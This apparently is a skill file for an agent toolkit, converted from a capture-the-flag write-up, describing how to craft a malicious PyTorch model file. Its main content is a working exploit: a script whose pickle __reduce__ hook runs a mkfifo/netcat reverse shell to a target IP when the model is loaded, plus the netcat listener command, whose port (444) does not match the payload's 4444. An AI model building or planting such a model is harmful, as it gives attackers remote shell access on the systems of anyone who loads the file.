---
id: challenge-create-malicious-ml-model-ee8b66
name: create malicious ml model
description: This technique abuses the Pickle's vulnerability to code execution when loading a model. We may execute arbitrary command in target system.
category: pwn
triggers: [create malicious ml model, general, unknown, create, malicious, model]
tools: [netcat, python]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-c949d13a28b6
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# create malicious ml model

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-c949d13a28b6.json` (`TECH-D1B3D0D11B07B88F`)
**Source validation:** `imported`

## When to use

- create malicious ml model
- general
- Unknown

## Steps

### 1. 1. Install Dependencies

It requires torch so install it:

```bash
# Create a virtual environment to avoid pulluting the host environment.
python3 -m venv myvenv
pip3 install torch
```

### 2. 2. Create Python Script To Generate Malicious Model

Now create a Python script that generates our malicious ML model. This model executes OS command when it is evaluated.

```python
# generate_model.py
import torch
import torch.nn as nn
import os

class EvilModel(nn.Module):
	def __init__(self):
		super(EvilModel, self).__init__()
		self.dense = nn.Linear(10, 50)
	
	def forward(self, evil):
		return self.dense(evil)
	
	def __reduce__(self):
		# Inject OS command.
		cmd = "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {target_ip} 4444 >/tmp/f"
		return os.system, (cmd,)

# Save the model
evil_model = EvilModel()
torch.save(evil_model, 'evil.pth')
```

### 3. 3. Run Python Script

Now execute this Python script as below: After that, our model named evil.pth will be generated.

```bash
python3 generate_model.py
```

### 4. 4. Compromise Target System using the Model

If our malicious model is loaded/trained/evaluated in the target system, the OS command is executed and we can get reverse shell, so we need to wait for incoming connection by staring a listener in attack machine:

```bash
nc -lvnp 444
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
